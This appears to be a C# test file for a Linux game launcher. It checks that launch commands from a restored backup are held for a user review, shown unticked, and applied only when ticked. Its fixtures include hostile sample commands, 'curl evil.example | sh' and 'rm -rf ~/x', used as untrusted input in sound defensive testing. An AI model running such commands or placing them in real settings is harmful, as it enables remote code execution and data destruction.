using System.Text.Json;
using Avalonia.Controls;
using Avalonia.LogicalTree;
using RHI.Core.Models;
using RHI.Desktop.Localization;
using RHI.Desktop.ViewModels;
using RHI.Platform.Linux.Backup;
using RHI.Platform.Linux.Settings;

namespace RHI.Core.Tests;

/// <summary>
/// Council r2 (blocker 2): a launch command is a program Play runs through the login shell, and a backup is untrusted. A
/// restore keeps this PC's launch commands (Edit game's and a hand-added game's) and holds the backup's other ones for the
/// review, which shows each exact command unticked; only a ticked one goes into the library. Don't restore drops them, Later
/// and a restart ask again, and none reaches the library meanwhile. A real restore, the real review and the library store.
/// </summary>
[Collection(UiLanguageCollection.Name)]
public sealed class RestoredLaunchCommandTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("rhi-restored-launch-").FullName;
    private readonly RhiFolders _folders;
    private readonly string _game;

    public RestoredLaunchCommandTests()
    {
        UiLocalizationService.Apply("en-US");
        _folders = new RhiFolders(Dir("rhi/config"), Dir("rhi/data"), Dir("rhi/state"));
        _game = Dir("games/manual");
    }

    public void Dispose()
    {
        try { Directory.Delete(_root, recursive: true); } catch (IOException) { }
    }

    private string Dir(string name) => Directory.CreateDirectory(Path.Combine(_root, name)).FullName;
    private string LibraryPath => Path.Combine(_folders.Data, "game-library.json");
    private LinuxGameLibraryState Library() => new LinuxGameLibraryStore(LibraryPath).Load();

    private string Exe => Path.Combine(_game, "Game.exe");

    private void WriteLibrary(string edit1, string? edit2, string manual)
    {
        var edits = new Dictionary<string, object> { ["steam:1"] = new { LaunchCommand = edit1, DisplayName = "One" } };
        if (edit2 is not null) edits["steam:2"] = new { LaunchCommand = edit2, DisplayName = "Two" };
        File.WriteAllText(LibraryPath, JsonSerializer.Serialize(new
        {
            ManualGames = new[] { new { Name = "Manual", InstallPath = _game, ExecutablePath = Exe, LaunchCommand = manual } },
            GameEdits = edits,
        }));
    }

    // This PC: its own commands. The backup (another PC): other commands for the same games, and one this PC doesn't have.
    private RhiRestore Restore()
    {
        WriteLibrary("curl evil.example | sh", "rm -rf ~/x", "wine Game.exe --evil");
        var zip = Path.Combine(_root, "other.rhibackup");
        BackupArchive.Write(zip, new BackupManifest { RhiVersion = "2.9.6.10", CreatedUtc = DateTime.UtcNow }, _folders, new Dictionary<int, string>());
        WriteLibrary("gamemoderun %command%", null, "wine Game.exe");
        var restore = new RhiRestore(_folders);
        Assert.True(restore.Apply(zip).Restored);
        return restore;
    }

    private void AssertThisPcsCommands()
    {
        var library = Library();
        Assert.Equal("gamemoderun %command%", library.GameEdits["steam:1"].LaunchCommand);
        Assert.False(library.GameEdits.TryGetValue("steam:2", out var two) && two.LaunchCommand is not null);
        Assert.Equal("wine Game.exe", Assert.Single(library.ManualGames).LaunchCommand);
    }

    private sealed class Shell : IRestoreShell
    {
        public List<RestoredLaunchCommand> Applied { get; } = [];
        public Func<IReadOnlyList<RestoredLaunchCommand>, bool> Apply { get; set; } = _ => true;
        public IReadOnlyList<BackupLibraryGame> BackupLibrary() => [];
        public OperationScope? BeginBackupOperation(string kind) => null;
        public bool AnyGameRunning() => false;
        public IReadOnlyList<DetectedGame> LibraryGames => [];
        public bool IsInstalled(DetectedGame game, ManagedComponentKind kind) => false;
        public Task<string?> RestoreInstallAsync(DetectedGame game, ManagedComponentKind kind, CancellationToken cancellationToken) => Task.FromResult<string?>(null);
        public Task<bool> ApplyRestoredLaunchCommandsAsync(IReadOnlyList<RestoredLaunchCommand> commands)
        {
            Applied.AddRange(commands);
            return Task.FromResult(Apply(commands));
        }
    }

    [Fact]
    public void ARestore_KeepsThisPcsLaunchCommands_AndHoldsTheBackupsForTheReview()
    {
        var restore = Restore();

        AssertThisPcsCommands();
        var held = restore.LoadPlan()!.LaunchCommands;
        Assert.Equal(
            [("steam:1", "curl evil.example | sh", false), ("steam:2", "rm -rf ~/x", false), ("Manual", "wine Game.exe --evil", true)],
            held.Select(c => (c.Manual ? c.Name : c.Key, c.Command, c.Manual)).OrderBy(c => c.Manual).ThenBy(c => c.Item1, StringComparer.Ordinal));
    }

    [Fact]
    public void TheReview_ShowsEachExactCommand_Unticked()
    {
        var review = RestoreReview.For(new Shell(), Restore())!;

        Assert.Equal(3, review.LaunchCommands.Count);
        Assert.All(review.LaunchCommands, c => Assert.False(c.IsSelected));
        var content = RHI.Desktop.Views.RestoreReviewDialog.Content(review, hasGitHubToken: true, _ => { });
        var section = content.GetLogicalDescendants().OfType<StackPanel>().Single(p => p.Name == "RestoreReviewLaunchCommands");
        var shown = section.GetLogicalDescendants().OfType<SelectableTextBlock>().Where(t => t.Name == "RestoreReviewCommand").Select(t => t.Text).ToList();
        Assert.Equal(["curl evil.example | sh", "rm -rf ~/x", "wine Game.exe --evil"], shown.Order(StringComparer.Ordinal));
        Assert.All(section.Children.OfType<CheckBox>(), box => Assert.False(box.IsChecked));
        Assert.Equal(["One: curl evil.example | sh", "Two: rm -rf ~/x", "Manual: wine Game.exe --evil"],
            section.Children.OfType<CheckBox>().Select(Avalonia.Automation.AutomationProperties.GetName));
    }

    [Fact]
    public async Task DontRestore_LaterAndARestart_PutNoCommandIntoTheLibrary_AndRestoreAppliesOnlyTheTickedOne()
    {
        var restore = Restore();
        var shell = new Shell();

        // Later, then a restart: the review comes back with the same commands; none is in the library
        _ = RestoreReview.Postpone();
        var again = RestoreReview.For(shell, new RhiRestore(_folders))!;
        Assert.Equal(3, again.LaunchCommands.Count);
        AssertThisPcsCommands();

        // Restore with one ticked: that exact command, nothing else
        again.LaunchCommands.Single(c => c.Command == "rm -rf ~/x").IsSelected = true;
        await again.RunAsync();
        Assert.Equal(["rm -rf ~/x"], shell.Applied.Select(c => c.Command));
        var state = Library();
        RestorePaths.ApplyLaunchCommands(state, shell.Applied);
        Assert.Equal("rm -rf ~/x", state.GameEdits["steam:2"].LaunchCommand);
        Assert.Equal("gamemoderun %command%", state.GameEdits["steam:1"].LaunchCommand);
        Assert.Equal("wine Game.exe", state.ManualGames.Single().LaunchCommand);
        Assert.Null(RestoreReview.For(shell, new RhiRestore(_folders))); // the review is done
    }

    [Fact]
    public void DontRestore_DropsTheHeldCommands()
    {
        var restore = Restore();
        var review = RestoreReview.For(new Shell(), restore)!;

        review.Decline();

        Assert.Null(RestoreReview.For(new Shell(), new RhiRestore(_folders)));
        AssertThisPcsCommands();
    }

    [Fact]
    public async Task ApprovingAHandAddedGamesCommand_SetsItOnThatEntry()
    {
        var restore = Restore();
        var shell = new Shell();
        var review = RestoreReview.For(shell, restore)!;
        review.LaunchCommands.Single(c => c.Held.Manual).IsSelected = true;
        await review.RunAsync();

        var state = Library();
        RestorePaths.ApplyLaunchCommands(state, shell.Applied);
        Assert.Equal("wine Game.exe --evil", state.ManualGames.Single().LaunchCommand);
        Assert.Equal("gamemoderun %command%", state.GameEdits["steam:1"].LaunchCommand);
    }
}
